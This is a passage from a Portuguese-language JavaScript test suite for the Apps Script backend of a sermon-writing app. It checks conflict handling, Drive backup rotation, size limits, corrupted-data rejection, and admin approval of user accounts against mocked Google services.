  const r = sermonMa({ content: "versão D" });
  assert.strictEqual(r.ok, true); assert.ok(!r.conflict);
  assert.strictEqual(mySermon("usr-conf").content, "versão D");
});
t("conflito em pregação longa devolve o texto inteiro da planilha", () => {
  const longo = "Linha longa ção.\n".repeat(4000);
  const a = sermonMa({ id: "usr-conf-long", content: longo });
  const r = sermonMa({ id: "usr-conf-long", content: "curta do outro aparelho" }, { baseUpdatedAt: "2000-01-01T00:00:00.000Z" });
  assert.strictEqual(r.conflict, true); assert.strictEqual(r.current.content, longo);
  assert.ok(a.ok);
});
t("cópia de conflito não vaza para outros usuários", () => {
  const r = E.call({ action: "login", email: "bia@x.com", pwKey: pwKeyFor("bia@x.com", "senhaBia123"), legacyHash: "" });
  assert.ok(!r.sermons.some(s => /cópia de conflito/.test(s.title)));
});

t("list_my_sermons traz as minhas (com e-mail) e as públicas dos outros, exige login", () => {
  assert.strictEqual(E.call({ action: "list_my_sermons" }).ok, false);
  const r = E.call({ action: "list_my_sermons", token: tokMa });
  assert.strictEqual(r.ok, true);
  assert.ok(r.sermons.some(s => s.id === "usr-conf" && s.userEmail === "ma@x.com" && s.updatedAt));
  assert.ok(r.sermons.every(s => s.visibility === "public" || s.userEmail === "ma@x.com"));
  assert.ok(r.serverTime > 0);
});

console.log("\n== Backup da planilha ==");
function fakeDrive(E) {
  const folders = {}, files = {}; let n = 0, now = Date.UTC(2026, 0, 5);
  const mkFile = (name, folderId) => { const id = "bk" + (++n); const f = { id, name, folderId, trashed: false }; files[id] = f; return f; };
  const wrapFile = f => ({ getId: () => f.id, getName: () => f.name, getUrl: () => "https://drive.google.com/file/" + f.id, setTrashed: v => { f.trashed = v; } });
  const wrapFolder = fo => ({ getId: () => fo.id, isTrashed: () => fo.trashed, getFiles: () => { const l = Object.values(files).filter(f => f.folderId === fo.id && !f.trashed).map(wrapFile); let i = 0; return { hasNext: () => i < l.length, next: () => l[i++] }; } });
  E.ctx.DriveApp = {
    getRootFolder: () => ({ getName: () => "root" }),
    createFolder: name => { const fo = { id: "fo" + (++n), name, trashed: false }; folders[fo.id] = fo; return wrapFolder(fo); },
    getFolderById: id => { if (!folders[id]) throw new Error("não achei"); return wrapFolder(folders[id]); },
    getFileById: id => ({ makeCopy: (name, folder) => wrapFile(mkFile(name, folder.getId())) })
  };
  E.ctx.Utilities.formatDate = (d, tz, fmt) => { now += 7 * 86400000; const x = new Date(now).toISOString(); return x.slice(0, 10) + " " + x.slice(11, 13) + "-" + x.slice(14, 16); };
  return { folders, files };
}
const BK = fakeDrive(E);
t("fazerBackupDaPlanilha cria a pasta uma vez e copia a planilha", () => {
  E.ctx.fazerBackupDaPlanilha(); E.ctx.fazerBackupDaPlanilha();
  assert.strictEqual(Object.keys(BK.folders).length, 1);
  assert.strictEqual(Object.values(BK.files).filter(f => !f.trashed).length, 2);
  assert.ok(Object.values(BK.files)[0].name.indexOf("Backup Verbo & Exegese — ") === 0);
  assert.ok(E.props.BACKUP_FOLDER_ID);
});
t("guarda só as 8 cópias mais novas; as antigas vão para a lixeira", () => {
  for (let i = 0; i < 10; i++) E.ctx.fazerBackupDaPlanilha();
  const vivos = Object.values(BK.files).filter(f => !f.trashed);
  assert.strictEqual(vivos.length, 8);
  const mortos = Object.values(BK.files).filter(f => f.trashed).map(f => f.name);
  const menorVivo = vivos.map(f => f.name).sort()[0];
  mortos.forEach(nm => assert.ok(nm < menorVivo, "apagou uma cópia mais nova que as guardadas"));
});
t("se a pasta de backup sumir, cria outra sem falhar", () => {
  delete BK.folders[E.props.BACKUP_FOLDER_ID];
  E.ctx.fazerBackupDaPlanilha();
  assert.ok(Object.keys(BK.folders).length === 1 && E.props.BACKUP_FOLDER_ID in BK.folders);
});
t("não apaga arquivos alheios que estejam na pasta", () => {
  BK.files.alheio = { id: "alheio", name: "Minhas fotos.zip", folderId: E.props.BACKUP_FOLDER_ID, trashed: false };
  for (let i = 0; i < 9; i++) E.ctx.fazerBackupDaPlanilha();
  assert.strictEqual(BK.files.alheio.trashed, false);
});
t("ativarBackupSemanal agenda 1 gatilho (sem duplicar) e desativar remove", () => {
  const trig = [];
  E.ctx.ScriptApp = {
    WeekDay: { MONDAY: "MON" },
    newTrigger: fn => { const o = { fn }; const b = { timeBased: () => b, onWeekDay: d => { o.day = d; return b; }, atHour: h => { o.hour = h; return b; }, create: () => { trig.push({ getHandlerFunction: () => o.fn, o }); } }; return b; },
    getProjectTriggers: () => trig.slice(),
    deleteTrigger: x => { trig.splice(trig.indexOf(x), 1); }
  };
  E.ctx.ativarBackupSemanal(); E.ctx.ativarBackupSemanal();
  assert.strictEqual(trig.length, 1); assert.strictEqual(trig[0].o.fn, "fazerBackupDaPlanilha"); assert.strictEqual(trig[0].o.day, "MON");
  E.ctx.desativarBackupSemanal();
  assert.strictEqual(trig.length, 0);
});

console.log("\n== Planilha cheia ==");
t("acrescentar linhas além das 1000 iniciais da aba não falha (a aba cresce)", () => {
  const tab = E.ss.insertSheet("Cheia");
  for (let i = 0; i < 1105; i++) E.ctx.appendRow_(tab, ["linha", String(i)]);
  assert.strictEqual(tab.rows.length, 1105);
  assert.strictEqual(tab.rows[1104][1], "1104");
});

console.log("\n== Integridade (Onda 2A) ==");
t("blob corrompido na aba Blobs bloqueia save_user_data com code CORRUPT sem apagar dados (BE-05)", () => {
  const sh = E.sheets.Blobs;
  const idx = sh.rows.findIndex(r => r[0] === "ana@x.com" && r[1] === "notes");
  if (idx >= 0) {
    const prev = sh.rows[idx][3];
    sh.rows[idx][3] = "{json-quebrado";
    const r = E.call({ action: "save_user_data", token: tokAna, studyNotes: { "1:1": { obs: "novo", _ts: 9999 } } });
    assert.strictEqual(r.ok, false); assert.strictEqual(r.code, "CORRUPT");
    assert.strictEqual(sh.rows[idx][3], "{json-quebrado");
    sh.rows[idx][3] = prev;
  } else {
    sh.rows.push(["ana@x.com", "notes", "0", "{json-quebrado"]);
    const r = E.call({ action: "save_user_data", token: tokAna, studyNotes: { "1:1": { obs: "novo", _ts: 9999 } } });
    assert.strictEqual(r.ok, false); assert.strictEqual(r.code, "CORRUPT");
    sh.rows.pop();
  }
});
t("save_sermon recusa conteúdo acima de MAX_SERMON sem truncar (BE-12)", () => {
  const r = E.call({ action: "save_sermon", token: tokAna, sermon: { id: "muito-grande", title: "Grande", content: "x".repeat(400001) } });
  assert.strictEqual(r.ok, false); assert.match(r.error, /limite/i);
});
t("save_sermon em conflito com createGoogleDoc usa título '(cópia de conflito)' (BE-12)", () => {
  const r1 = E.call({ action: "save_sermon", token: tokAna, sermon: { id: "conf-doc", title: "Original", content: "v1" } });
  assert.strictEqual(r1.ok, true);
  const r3 = E.call({ action: "save_sermon", token: tokAna, createGoogleDoc: true, baseUpdatedAt: "2020-01-01T00:00:00.000Z", sermon: { id: "conf-doc", title: "Original", content: "v3" } });
  assert.strictEqual(r3.ok, true); assert.strictEqual(r3.conflict, true);
  assert.ok(E.createdDocs.some(d => d.includes("cópia de conflito")));
});
t("MAX_USER_DATA também contabiliza illusDeleted (BE-08)", () => {
  const bigDel = {};
  for (let i = 0; i < 100000; i++) bigDel["ilus-" + (1000000000 + i)] = 9999999999999;
  const r = E.call({ action: "save_user_data", token: tokAna, illusDeleted: bigDel });
  assert.strictEqual(r.ok, false); assert.match(r.error, /limite/i);
});

console.log("\n== Onda 3 ==");
t("ping responde sem chamar SpreadsheetApp.openById (BE-17)", () => {
  const origOpen = E.ctx.SpreadsheetApp.openById;
  E.ctx.SpreadsheetApp.openById = () => { throw new Error("não deveria abrir a planilha"); };
  try {
    const r = E.call({ action: "ping" });
    assert.strictEqual(r.ok, true);
    assert.strictEqual(r.version, 6);
    assert.ok(r.serverTime > 0);
  } finally {
    E.ctx.SpreadsheetApp.openById = origOpen;
  }
});
t("save_user_data lê a aba Blobs apenas 1 vez e reduz/atualiza chunks (BE-03)", () => {
  const sh = E.sheets.Blobs;
  const origGetDataRange = sh.getDataRange.bind(sh);
  let reads = 0;
  sh.getDataRange = () => { reads++; return origGetDataRange(); };
  try {
    const big = "b".repeat(110000);
    const r1 = E.call({ action: "save_user_data", token: tokAna, studyNotes: { "99:1": { obs: big, _ts: 50000 } } });
    assert.strictEqual(r1.ok, true);
    assert.strictEqual(reads, 1, "esperado 1 leitura de Blobs, veio " + reads);
    reads = 0;
    const r2 = E.call({ action: "save_user_data", token: tokAna, studyNotes: { "99:1": { obs: "curto", _ts: 60000 } } });
    assert.strictEqual(r2.ok, true);
    assert.strictEqual(reads, 1, "esperado 1 leitura de Blobs ao encolher, veio " + reads);
    assert.strictEqual(r2.userData.studyNotes["99:1"].obs, "curto");
  } finally {
    sh.getDataRange = origGetDataRange;
  }
});
t("fetch_ligonier trata resposta não-JSON com mensagem amigável (BE-17)", () => {
  const origFetch = E.ctx.UrlFetchApp.fetch;
  const prevLig = E.cache.lig;
  delete E.cache.lig;
  E.ctx.UrlFetchApp.fetch = () => ({ getResponseCode: () => 200, getContentText: () => "<html>erro</html>" });
  try {
    const r = E.call({ action: "fetch_ligonier", query: "graca" });
    assert.strictEqual(r.ok, false);
    assert.match(r.error, /inválida/i);
  } finally {
    E.ctx.UrlFetchApp.fetch = origFetch;
    if (prevLig !== undefined) E.cache.lig = prevLig;
    else delete E.cache.lig;
  }
});

console.log("\n== Administração e Aprovação de Usuários (v6) ==");
t("request_access cria conta pendente sem token e só informa pendência com a senha certa", () => {
  E.props.REGISTRATION_OPEN = "false";
  E.props.ALLOWED_EMAILS = "";
  E.props.ADMIN_EMAILS = "ana@x.com";
  const r = E.call({ action: "request_access", email: "esposa@x.com", name: "Esposa", pwKey: pwKeyFor("esposa@x.com", "senha1234") });
  assert.strictEqual(r.ok, true);
  assert.strictEqual(r.pending, true);
  assert.strictEqual(r.token, undefined);
  const wrong = E.call({ action: "login", email: "esposa@x.com", pwKey: pwKeyFor("esposa@x.com", "errada999"), legacyHash: "" });
  assert.strictEqual(wrong.ok, false);
  assert.match(wrong.error, /inválidos/i);
  const right = E.call({ action: "login", email: "esposa@x.com", pwKey: pwKeyFor("esposa@x.com", "senha1234"), legacyHash: "" });
  assert.strictEqual(right.ok, false);
  assert.match(right.error, /aprovação/i);
});
t("não-admin recebe FORBIDDEN nas ações administrativas", () => {
  E.props.ALLOWED_EMAILS = "comum@x.com";
  const reg = E.call({ action: "register", email: "comum@x.com", name: "Comum", pwKey: pwKeyFor("comum@x.com", "senha1234") });
  assert.strictEqual(reg.ok, true);
  assert.strictEqual(reg.user.isAdmin, false);
  const list = E.call({ action: "admin_list_users", token: reg.token });
  assert.strictEqual(list.ok, false);
  assert.strictEqual(list.code, "FORBIDDEN");
  const app = E.call({ action: "admin_approve_user", token: reg.token, targetEmail: "esposa@x.com" });
  assert.strictEqual(app.ok, false);
  assert.strictEqual(app.code, "FORBIDDEN");
});
t("admin lista sem vazar hashes, aprova pendente, bloqueia ativo e não bloqueia a si mesmo", () => {
  const list = E.call({ action: "admin_list_users", token: tokAna });
  assert.strictEqual(list.ok, true);
  assert.ok(list.users.some(u => u.email === "esposa@x.com" && u.status === "pending"));
  assert.ok(list.users.every(u => u.passwordHash === undefined && u.salt === undefined));
  const selfBlk = E.call({ action: "admin_reject_user", token: tokAna, targetEmail: "ana@x.com" });
  assert.strictEqual(selfBlk.ok, false);
  const app = E.call({ action: "admin_approve_user", token: tokAna, targetEmail: "esposa@x.com" });
  assert.strictEqual(app.ok, true);
  const logOk = E.call({ action: "login", email: "esposa@x.com", pwKey: pwKeyFor("esposa@x.com", "senha1234"), legacyHash: "" });
  assert.strictEqual(logOk.ok, true);
  assert.ok(logOk.token);
  const blk = E.call({ action: "admin_reject_user", token: tokAna, targetEmail: "esposa@x.com" });
  assert.strictEqual(blk.ok, true);
  const logBlk = E.call({ action: "login", email: "esposa@x.com", pwKey: pwKeyFor("esposa@x.com", "senha1234"), legacyHash: "" });
  assert.strictEqual(logBlk.ok, false);
  assert.match(logBlk.error, /suspensa/i);
});
t("admin pré-libera e-mail e alterna cadastro aberto/fechado", () => {
  const allow = E.call({ action: "admin_allow_email", token: tokAna, targetEmail: "amigo@x.com" });
  assert.strictEqual(allow.ok, true);
  assert.ok(allow.allowedEmails.includes("amigo@x.com"));
  const reg = E.call({ action: "register", email: "amigo@x.com", name: "Amigo", pwKey: pwKeyFor("amigo@x.com", "senha1234") });
  assert.strictEqual(reg.ok, true);
  const openRes = E.call({ action: "admin_set_registration_open", token: tokAna, open: true });
  assert.strictEqual(openRes.registrationOpen, true);
  const closeRes = E.call({ action: "admin_set_registration_open", token: tokAna, open: false });
  assert.strictEqual(closeRes.registrationOpen, false);
});

console.log(`\n${passed} verificações passaram.`);
